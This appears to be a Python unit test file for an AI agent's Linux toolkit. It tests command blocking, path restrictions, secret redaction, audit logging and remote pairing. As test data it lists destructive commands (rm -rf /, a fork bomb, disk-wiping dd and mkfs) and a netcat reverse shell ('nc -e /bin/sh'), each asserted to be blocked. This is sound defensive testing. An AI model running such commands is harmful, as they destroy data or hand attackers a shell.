"""Comprehensive unit & integration tests for P0-P3 security, watchdog, toolkit, skills, and RC enhancements."""

from __future__ import annotations

import asyncio
import json
import tempfile
import unittest
from pathlib import Path
from unittest.mock import MagicMock

from tchiko.agent_engine import TchikoAgentEngine
from tchiko.config_manager import ConfigManager
from tchiko.remote.server import ensure_tls_cert
from tchiko.remote.service import RemoteControlService
from tchiko.skills_loader import SkillsLoader
from tchiko.system_tools import LinuxSystemToolkit, PackageManager, is_sensitive_file, redact_secrets
from tchiko.watchdog import SystemWatchdog


class TestSecurityAndConfigValidation(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg_path = Path(self.tmp.name) / "settings.json"
        self.config = ConfigManager(config_path=self.cfg_path)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_hardcoded_catastrophic_commands_always_blocked(self) -> None:
        self.config.set_all_permissions(True)
        for bad in (
            "rm -rf /",
            "r\\m -rf /",
            ":(){ :|:& };:",
            "dd if=/dev/zero of=/dev/sda",
            "mkfs.ext4 /dev/nvme0n1",
        ):
            ok, reason = self.config.is_command_allowed(bad)
            self.assertFalse(ok, f"Expected blocked: {bad}")
            self.assertIn("safety policy", reason.lower())

    def test_regex_denylist_and_allowlist_enforcement(self) -> None:
        self.config.data["permissions"]["command_denylist"] = ["re:\\bnc\\s+-e\\b"]
        ok, _ = self.config.is_command_allowed("nc -e /bin/sh 1.2.3.4 4444")
        self.assertFalse(ok)

        self.config.data["permissions"]["command_denylist"] = []
        self.config.data["permissions"]["command_allowlist"] = ["ls", "echo", "df"]
        self.assertTrue(self.config.is_command_allowed("ls -la && echo hi")[0])
        ok_disallowed, reason = self.config.is_command_allowed("ls -la && curl https://example.com")
        self.assertFalse(ok_disallowed)
        self.assertIn("command_allowlist", reason)

    def test_path_traversal_and_readonly_protection(self) -> None:
        self.config.set_all_permissions(False)
        self.config.data["agent"]["workspace_dir"] = self.tmp.name
        self.config.data["permissions"]["non_workspace_file_access"] = "deny"

        inside = str(Path(self.tmp.name) / "notes.txt")
        self.assertTrue(self.config.is_path_allowed(inside, write=True)[0])
        ok_out, reason = self.config.is_path_allowed("/etc/hosts", write=False)
        self.assertFalse(ok_out)
        self.assertIn("traversal", reason.lower())

        self.config.data["permissions"]["tool_execution_policy"] = "strict"
        ok_ro, _ = self.config.is_path_allowed(inside, write=True)
        self.assertFalse(ok_ro)

    def test_corrupted_json_falls_back_to_safe_supervised_defaults(self) -> None:
        self.cfg_path.write_text("{broken json...", encoding="utf-8")
        reloaded = ConfigManager(config_path=self.cfg_path)
        self.assertFalse(reloaded.is_all_permissions_approved())
        self.assertEqual(reloaded.data["permissions"]["tool_execution_policy"], "request-review")
        self.assertTrue(reloaded.data["permissions"]["terminal_sandbox"])
        self.assertNotIn("*", reloaded.data["permissions"].get("command_allowlist", []))

    def test_schema_validation_catches_invalid_values(self) -> None:
        self.assertEqual(self.config.validate_config(), [])
        self.config.data["permissions"]["tool_execution_policy"] = "yolo"
        self.config.data["ghost_widget"]["size"] = 9999
        errs = self.config.validate_config()
        self.assertGreaterEqual(len(errs), 2)


class TestRedactionAuditAndToolkit(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg = ConfigManager(config_path=Path(self.tmp.name) / "settings.json")
        self.cfg.set_all_permissions(True)
        self.audit_path = Path(self.tmp.name) / "audit_log.jsonl"
        self.toolkit = LinuxSystemToolkit(self.cfg, audit_log_path=self.audit_path)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_secrets_redaction_and_sensitive_file_view(self) -> None:
        raw = "export API_KEY=supersecretvalue123\nBearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\nsk-proj-1234567890abcdefghij"
        redacted = redact_secrets(raw)
        self.assertNotIn("supersecretvalue123", redacted)
        self.assertNotIn("sk-proj-1234567890abcdefghij", redacted)
        self.assertIn("[REDACTED", redacted)
        jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc123def456"
        self.assertNotIn(jwt, redact_secrets(f"use {jwt} now"))

        env_file = Path(self.tmp.name) / ".env"
        env_file.write_text("DB_PASSWORD=my_secret_pw_99\nAPP_ENV=prod\n", encoding="utf-8")
        self.assertTrue(is_sensitive_file(env_file))
        res = self.toolkit.view_file_lines(str(env_file))
        self.assertTrue(res.ok)
        self.assertNotIn("my_secret_pw_99", res.output)
        self.assertIn("[REDACTED]", res.output)

    def test_audit_log_records_shell_and_file_actions(self) -> None:
        r = self.toolkit.run_shell_command("echo audit_test_ok")
        self.assertTrue(r.ok)
        f = Path(self.tmp.name) / "hello.txt"
        w = self.toolkit.write_file_content(str(f), "hello world")
        self.assertTrue(w.ok)

        self.assertTrue(self.audit_path.exists())
        lines = [json.loads(ln) for ln in self.audit_path.read_text(encoding="utf-8").splitlines() if ln.strip()]
        actions = [e["action"] for e in lines]
        self.assertIn("bash", actions)
        self.assertIn("file_write", actions)

        log_res = self.toolkit.get_audit_log(limit=10)
        self.assertTrue(log_res.ok)
        self.assertIn("Security Audit Log", log_res.output)

    def test_package_manager_and_log_audit(self) -> None:
        backend = PackageManager.detect_backend()
        self.assertIn(backend, ("apt", "dnf", "pacman", "apk", "unknown"))
        log_res = self.toolkit.audit_log_sizes()
        self.assertTrue(log_res.ok)
        self.assertIn("Log & Journald Size Audit", log_res.output)


class TestWatchdogSkillsAndEngineEnhancements(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg = ConfigManager(config_path=Path(self.tmp.name) / "settings.json")
        self.cfg.set_all_permissions(True)
        self.toolkit = LinuxSystemToolkit(self.cfg, audit_log_path=Path(self.tmp.name) / "audit.jsonl")

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_watchdog_thresholds_and_journal_parsing(self) -> None:
        fake_tk = MagicMock()
        fake_tk.get_system_telemetry.return_value = {"ram_percent": 95.2, "disk_percent": 40.0}
        wd = SystemWatchdog(fake_tk, on_anomaly=lambda _m: None, enable_journal_stream=False)
        alert = wd.check_once()
        self.assertIsNotNone(alert)
        assert alert is not None
        self.assertIn("95.2%", alert)
        # Cooldown prevents duplicate immediate alert
        self.assertIsNone(wd.check_once())

        oom_line = json.dumps({"_SYSTEMD_UNIT": "docker.service", "MESSAGE": "Out of memory: Killed process 4242 (python3)"})
        j_alert = wd.parse_journal_event(oom_line)
        self.assertIsNotNone(j_alert)
        assert j_alert is not None
        self.assertIn("docker.service", j_alert)
        self.assertIn("Out of memory", j_alert)

        benign_line = json.dumps({"_SYSTEMD_UNIT": "cron.service", "MESSAGE": "Started hourly cron job"})
        self.assertIsNone(wd.parse_journal_event(benign_line))

    def test_skills_loader_matches_bundled_skills(self) -> None:
        loader = SkillsLoader()
        self.assertGreaterEqual(len(loader.list_skills()), 1)
        matched = loader.match_skills("postgres database slow query vacuum")
        self.assertTrue(any("postgres" in s.name.lower() for s in matched))

    def test_engine_native_tools_and_new_slash_commands(self) -> None:
        tag = TchikoAgentEngine._native_call_to_tag("bash", {"command": "uname -a"})
        self.assertEqual(tag, "<bash>uname -a</bash>")
        k8s_tag = TchikoAgentEngine._native_call_to_tag("diagnose_kubernetes", {"namespace": "prod"})
        self.assertEqual(k8s_tag, '<k8s namespace="prod" />')

        actions = TchikoAgentEngine._extract_tool_actions('<k8s namespace="default" /> <logs action="audit" /> <pkg action="search" name="ripgrep" />')
        tools = [a["tool"] for a in actions]
        self.assertEqual(tools, ["k8s", "logs", "pkg"])

        engine = TchikoAgentEngine(self.cfg, self.toolkit)
        self.toolkit.run_shell_command("echo hello")
        out_chunks: list[str] = []
        done = asyncio.run(
            engine._try_handle_slash_commands(
                "/audit-log 5",
                lambda _t: None,
                lambda _n, _a: None,
                lambda tok: out_chunks.append(tok),
                lambda _full: None,
                lambda _st: None,
                None,
            )
        )
        self.assertTrue(done)
        self.assertIn("Security Audit Log", "".join(out_chunks))

    def test_rc_custom_tls_and_pairing_security(self) -> None:
        cert = Path(self.tmp.name) / "custom.pem"
        key = Path(self.tmp.name) / "custom.key"
        cert.write_text("CERT", encoding="utf-8")
        key.write_text("KEY", encoding="utf-8")
        c_out, k_out = ensure_tls_cert(Path(self.tmp.name) / "tls", custom_cert=cert, custom_key=key)
        self.assertEqual((c_out, k_out), (cert, key))

        fp = RemoteControlService.compute_device_fingerprint("Pixel 9", "abcd1234")
        self.assertEqual(len(fp), 16)
        svc = RemoteControlService(
            config=self.cfg,
            toolkit=self.toolkit,
            engine=TchikoAgentEngine(self.cfg, self.toolkit),
            pair_store_path=Path(self.tmp.name) / "paired.json",
        )
        sess = svc.new_pairing_session()
        self.assertTrue(sess.active)
        svc.revoke_pairing_session()
        self.assertFalse(svc.status_snapshot()["pairing_active"])
        self.cfg.data.setdefault("voice", {})["vllm_tts_base_url"] = ""
        self.cfg.data["voice"]["vllm_tts_url"] = "http://127.0.0.1:8123"
        self.assertEqual(svc._public_config(self.cfg.data)["voice"]["vllm_tts_url"], "")
        for _ in range(6):
            svc._record_pairing_attempt("10.0.0.5")
        self.assertTrue(svc._is_pairing_rate_limited("10.0.0.5"))

    def test_parallel_concurrent_tasks_run_simultaneously(self) -> None:
        import re
        import threading
        import time
        from unittest.mock import patch

        from tchiko.system_tools import ToolResult

        engine = TchikoAgentEngine(self.cfg, self.toolkit)
        done_events = [threading.Event() for _ in range(3)]
        results: list[str] = ["", "", ""]
        active_lock = threading.Lock()
        active_count = 0
        peak_concurrent = 0
        mock_entered = 0
        release_all = threading.Event()

        def mock_run_shell(cmd: str, *args, **kwargs) -> ToolResult:
            nonlocal active_count, peak_concurrent, mock_entered
            m = re.search(r"task_(\d+)", cmd)
            task_id = m.group(1) if m else "?"
            with active_lock:
                mock_entered += 1
                active_count += 1
                peak_concurrent = max(peak_concurrent, active_count)
                if mock_entered >= 3:
                    release_all.set()
            try:
                if not release_all.wait(timeout=20.0):
                    return ToolResult(
                        ok=False,
                        title="mock shell timeout",
                        output="timed out waiting for parallel peers",
                        command=cmd,
                        exit_code=124,
                    )
                time.sleep(0.2)
                return ToolResult(
                    ok=True,
                    title="mock shell",
                    output=f"task_{task_id}\n",
                    command=cmd,
                    exit_code=0,
                    duration_ms=200,
                )
            finally:
                with active_lock:
                    active_count -= 1

        t0 = time.monotonic()
        with patch.object(self.toolkit, "run_shell_command", side_effect=mock_run_shell):
            for idx in range(3):

                def _make_done(i: int):
                    def _cb(full: str) -> None:
                        results[i] = full
                        done_events[i].set()

                    return _cb

                engine.process_prompt_async(
                    prompt=f"$ sleep 0.25 && echo task_{idx}",
                    on_thought=lambda _t: None,
                    on_tool_call=lambda _n, _a: None,
                    on_token=lambda _tok: None,
                    on_complete=_make_done(idx),
                    on_state_change=lambda _st: None,
                )

            for ev in done_events:
                self.assertTrue(ev.wait(timeout=20.0), "Parallel task timed out")
        elapsed = time.monotonic() - t0
        for idx in range(3):
            self.assertIn(f"task_{idx}", results[idx])
        self.assertGreaterEqual(
            peak_concurrent,
            3,
            f"Expected three overlapping shell runs, peak={peak_concurrent}",
        )
        # Overlap is the parallelism check. Scheduler delay before the three mock
        # shells enter can exceed a tight wall-clock bound on a loaded CI runner.
        self.assertLess(elapsed, 8.0, f"Parallel tasks stalled, took {elapsed:.2f}s")


if __name__ == "__main__":
    unittest.main()
